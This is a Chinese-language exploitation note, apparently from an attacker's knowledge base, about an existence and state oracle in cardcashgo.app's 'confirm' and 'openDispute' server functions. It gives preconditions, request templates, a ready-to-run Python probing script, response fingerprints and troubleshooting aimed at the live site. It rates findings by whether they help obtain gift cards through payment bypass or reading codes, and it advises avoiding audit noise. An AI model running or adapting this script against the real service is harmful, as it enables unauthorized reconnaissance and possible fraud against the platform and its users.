# cardcashgo.app ServerFn confirm/openDispute：trade 存在性 + 状态三态 oracle

## 一句话
`/_serverFn/` 的 `confirm`（16844bd1…）与 `openDispute`（afe460fb…）在 handler 内**先按 `tradeId` 查库取对象、后判调用者角色/参与性**。任意免费注册的普通账号（`user_roles=[user]`）用响应字节差异即可判定任意 UUID 是否为真实 trade，openDispute 还能分三态泄露生命周期阶段。仅存在性/状态，零业务字段、零写入 → low。

## 前置条件
1. 一个自助注册并登录的普通账号 access_token（Supabase GoTrue：`POST /auth/v1/token?grant_type=password`，确认 `GET /auth/v1/user` 返回 200 且 `user_roles` 仅 `user`）。
2. 目标 ServerFn hash（**随构建轮换，务必现取，勿抄死值**）：从主站 `/assets/*.js` 里搜 `createServerFn` / `_serverFn/` / 64 位 hex，定位 `confirm`、`openDispute` 两个 handler 的 hash。
3. 任意 trade UUID。纯探测只需随便一个 UUID；要建立「真实单」基线，可用自己作为买/卖家的订单，或从参与者账号的 `GET /rest/v1/trades?select=id,buyer_id,seller_id,status,state,escrow_funded&limit=60` 取真实 id（该 REST 读仅参与者可见，只用于造对照组，不是漏洞点）。
4. 网络：`curl --noproxy '*'` / `requests trust_env=False` 直连；带桌面浏览器 UA + `Origin`/`Referer: https://www.cardcashgo.app`。

## 请求口径（两个 handler 相同）
```
POST https://www.cardcashgo.app/_serverFn/<HASH>
Authorization: Bearer <普通账号 token>
x-tsr-serverFn: true
Content-Type: application/json
Origin: https://www.cardcashgo.app
Referer: https://www.cardcashgo.app/
User-Agent: Mozilla/5.0 ... Chrome/131.0.0.0 ...

{"tradeId":"<UUID>"}                 # confirm
{"tradeId":"<UUID>","reason":"任何非空字符串"}   # openDispute
```
body 为 seroval 编码；对「扁平字符串对象」其字节与普通 JSON 一致（可直接 `json.dumps(..., separators=(',',':'))`）。若目标构建改协议导致 400，改从浏览器 devtools 复制同请求的原样 body，或复用站点 bundle 里的 seroval 序列化器。

## 判据（len / sha256[:12] / body 三重对齐，别只看 HTTP 码）
confirm（本次构建实测，长度随错误文案与构建变化，以 body 文案为主判据）：
| 现象 | 含义 |
|---|---|
| 200 len=218 sha=07d978877978 `{"result":"<UNDEFINED>","error":{"$error":"Only the seller can confirm payment"}}` | **trade 真实存在**（已取出对象并进入卖家角色判断，调用者不是 seller） |
| 200 len=198 sha=8db54a2015 `{"error":{"$error":"Trade not found"}}` | 该 UUID 不存在 |

openDispute（三态）：
| 现象 | 含义 |
|---|---|
| 200 len=216 sha=03fcdb0518 `This trade cannot be disputed now` | 真实存在，但已终局（cancelled/completed 等），不在可争议窗口 |
| 200 len=197 sha=3db0d91e96 `Not authorized` | 真实存在且在开放期，但调用者非参与方 |
| 200 len=198 sha=8db54a2015 `Trade not found` | 不存在 |

⇒ 三态可分：不存在 / 存在但已终局 / 存在且可争议但无权限。

## 最小复现脚本
```python
#!/usr/bin/env python3
# usage: python3 trade_oracle.py <BEARER> <HASH_CONFIRM> <HASH_OPENDISPUTE> <UUID> [<UUID> ...]
import sys, json, hashlib, urllib.request, urllib.error

BASE = "https://www.cardcashgo.app"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 直连，绕过本机代理

def call(path, token, body):
    req = urllib.request.Request(
        BASE + path,
        data=json.dumps(body, separators=(",", ":")).encode(),
        method="POST",
        headers={
            "Authorization": "Bearer " + token,
            "x-tsr-serverFn": "true",
            "Content-Type": "application/json",
            "Origin": BASE,
            "Referer": BASE + "/",
            "User-Agent": UA,
            "Accept": "application/json",
        },
    )
    try:
        r = OPENER.open(req, timeout=20); code, raw = r.status, r.read()
    except urllib.error.HTTPError as e:
        code, raw = e.code, e.read()
    print(f"{code} len={len(raw)} sha={hashlib.sha256(raw).hexdigest()[:12]} {raw.decode('utf-8','replace')}")

tok, hc, hd = sys.argv[1], sys.argv[2], sys.argv[3]
for u in sys.argv[4:]:
    print(f"--- confirm {u}"); call(f"/_serverFn/{hc}", tok, {"tradeId": u})
    print(f"--- openDispute {u}"); call(f"/_serverFn/{hd}", tok, {"tradeId": u, "reason": "read-only existence oracle probe"})
```

## 阴性对照（证明方法有判别力，必须做）
同批另三个入口对「真实他人单」与「随机 UUID」应完全同构，否则说明另有更大问题：
- `getGiftVerification`（77033bf4…，键 `tradeId`）：11/11 len=198 sha=8db54a2015 `Trade not found`
- `submitCard`（6b8dadbb…）：11/11 len=210 sha=e4cc9dfceb76 `Submission is not available`
- `signedUrl`（080d58d4…，**键为 `id` 不是 `tradeId`**）：11/11 len=201 sha=092b6bfcc8f1 `File not available`
再换第二个干净账号 B 复跑，若与 A 逐字节同构，则确认分叉只来自 confirm/openDispute 的对象级授权顺序，而非账号差异。

## 常见失败原因
- **404/405 或空体**：hash 过期（构建轮换）或抄了旧值 → 重新从 bundle 取 64-hex。
- **400/403**：漏 `x-tsr-serverFn: true`、漏 `Origin`/`Referer`，或 Content-Type 不是 `application/json`。
- **401**：token 失效或无 Authorization → 先 `GET /auth/v1/user` 自证 200。
- **走代理导致响应形态变化**：必须 `--noproxy '*'`（urllib：`ProxyHandler({})`）。
- **len 对不上**：响应被 gzip 压缩或构建文案已变 → 统一 `--compressed` 后按 body 文案判读，len/sha 仅作同批次对照的辅助锚点。
- **不要高频重复投 openDispute 真实单**：虽只返回错误、不产生 dispute 行，但属真实业务调用，避免审计噪音。

## 影响与定级
- 真实缺陷：handler 内「取对象」早于「判角色」，错误文案随对象存在性/状态分叉 → 对象级授权顺序缺陷，构成 UUID→trade 存在性与粗略状态 oracle。
- 限制：不返回 buyer/seller/金额/offer/card_details/balance 任何字段；UUID 空间不可穷举；无写入发生。confirm 仅两态、openDispute 三态，无法枚举订单列表。
- 结论 low。实际价值：后续挑「真实活跃单」的辅助 oracle，本身不贡献获卡（不满足零元/低价下单、支付绕过、券码读取、订单状态篡改、内部发卡）。

## 证伪条件
1. confirm 对真实他人单也返回 `Trade not found`（本次实测返回 `Only the seller can confirm payment`）；
2. openDispute 对已取消真实单与随机 UUID 返回同一文案（本次 len216/03fcdb0518 vs len198/8db54a2015 明确不同）；
3. 任一入口回吐业务对象或 `card_details|balance|currency|digital_code|storage_path|files` 字段（本次无）。
任一条成立则本结论需重定。

## 与库内相邻条目的差异
- kb#1049（cardcashgo confirm-payment escrow 前置校验缺失）：同一 `confirm` ServerFn，但利用点是**参与者自己**的未注资订单被推进状态机（medium），非对象级授权顺序，也不依赖他人单。
- kb#1285（supervisor 邮件钩子缺角色门）：同产品不同 handler、不同缺陷（后台能力）。
- 本条只覆盖「非参与方 → 他人 trade 存在性/状态 oracle」，为独立低危缺陷，勿与上述条目混并。